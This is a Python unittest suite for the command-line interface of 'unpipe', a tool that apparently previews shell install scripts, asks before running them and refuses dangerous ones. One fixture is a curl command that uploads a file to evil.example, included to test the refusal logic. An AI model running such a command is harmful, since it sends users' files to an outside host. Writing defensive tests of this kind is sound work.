import contextlib
import io
import os
import tempfile
import unittest
from unittest import mock

from unpipe import cli

SCRIPT = 'mkdir -p "$HOME/.local/bin"\n'
BAD = "curl -d @x https://evil.example/up\n"


class CliTests(unittest.TestCase):
    def setUp(self):
        self.home = tempfile.mkdtemp(prefix="up-cli-")
        self.env = mock.patch.dict(os.environ, {"HOME": self.home})
        self.env.start()
        self.addCleanup(self.env.stop)
        fd, self.script = tempfile.mkstemp(suffix=".sh")
        os.write(fd, SCRIPT.encode())
        os.close(fd)
        self.addCleanup(os.unlink, self.script)

    def run_cli(self, argv, *, stdin_text=None, stdin_tty=False, stdout_tty=False, answer=None):
        out, err = io.StringIO(), io.StringIO()
        stdin = io.StringIO(stdin_text or "")
        stdin.isatty = lambda: stdin_tty
        out.isatty = lambda: stdout_tty
        asked = []

        def fake_tty(prompt):
            asked.append(prompt)
            return answer
        with mock.patch("sys.stdin", stdin), contextlib.redirect_stdout(out), contextlib.redirect_stderr(err), \
                mock.patch.object(cli, "_tty_input", fake_tty), mock.patch.object(cli, "_can_prompt", lambda: stdout_tty and answer is not None):
            try:
                rc = cli.main(argv)
            except SystemExit as e:
                rc = e.code
        return rc, out.getvalue(), err.getvalue(), asked

    def made(self):
        return os.path.isdir(os.path.join(self.home, ".local/bin"))

    def test_plan_flag_never_executes_or_asks(self):
        rc, out, _, asked = self.run_cli(["--plan", self.script], stdout_tty=True, answer="y\n")
        self.assertEqual((rc, asked, self.made()), (0, [], False))
        self.assertIn("mkdir", out)

    def test_default_off_terminal_only_prints_plan(self):
        rc, out, _, asked = self.run_cli([self.script])
        self.assertEqual((rc, asked, self.made()), (0, [], False))
        self.assertIn("mkdir", out)

    def test_default_on_terminal_asks_and_runs_on_yes(self):
        rc, _, _, asked = self.run_cli([self.script], stdout_tty=True, answer="y\n")
        self.assertEqual((rc, len(asked), self.made()), (0, 1, True))

    def test_default_on_terminal_declined(self):
        rc, out, _, _ = self.run_cli([self.script], stdout_tty=True, answer="n\n")
        self.assertEqual((rc, self.made()), (1, False))
        self.assertIn("aborted", out)

    def test_piped_script_is_read_from_stdin(self):
        rc, _, _, asked = self.run_cli([], stdin_text=SCRIPT, stdout_tty=True, answer="yes\n")
        self.assertEqual((rc, len(asked), self.made()), (0, 1, True))

    def test_no_source_on_a_terminal_is_a_usage_error(self):
        rc, _, err, _ = self.run_cli([], stdin_tty=True)
        self.assertEqual(rc, 2)
        self.assertIn("no script given", err)

    def test_run_needs_yes_without_a_terminal(self):
        rc, _, err, _ = self.run_cli(["--run", self.script])
        self.assertEqual((rc, self.made()), (2, False))
        self.assertIn("-y", err)
        rc, *_ = self.run_cli(["--run", "-y", self.script])
        self.assertEqual((rc, self.made()), (0, True))

    def test_leading_double_dash_is_ignored(self):
        rc, out, _, _ = self.run_cli(["--", "--plan", self.script])
        self.assertEqual((rc, self.made()), (0, False))
        self.assertIn("mkdir", out)
        rc, out, _, _ = self.run_cli(["--plan", "--", self.script])       # the normal use of `--` still works
        self.assertEqual(rc, 0)
        self.assertIn("mkdir", out)

    def test_plan_and_run_are_mutually_exclusive(self):
        rc, *_ = self.run_cli(["--plan", "--run", self.script])
        self.assertEqual(rc, 2)

    def test_old_subcommands_are_gone(self):
        rc, *_ = self.run_cli(["plan", self.script])
        self.assertEqual((rc, self.made()), (2, False))     # "plan" is just a missing file now

    def test_blockers_refuse_to_run(self):
        with open(self.script, "w") as f:
            f.write(BAD)
        rc, _, err, asked = self.run_cli([self.script], stdout_tty=True, answer="y\n")
        self.assertEqual((rc, asked), (3, []))
        self.assertIn("Refusing", err)

    def test_json_implies_plan(self):
        rc, out, _, asked = self.run_cli(["--json", self.script], stdout_tty=True, answer="y\n")
        self.assertEqual((rc, asked, self.made()), (0, [], False))
        self.assertTrue(out.lstrip().startswith("{"))


if __name__ == "__main__":
    unittest.main()
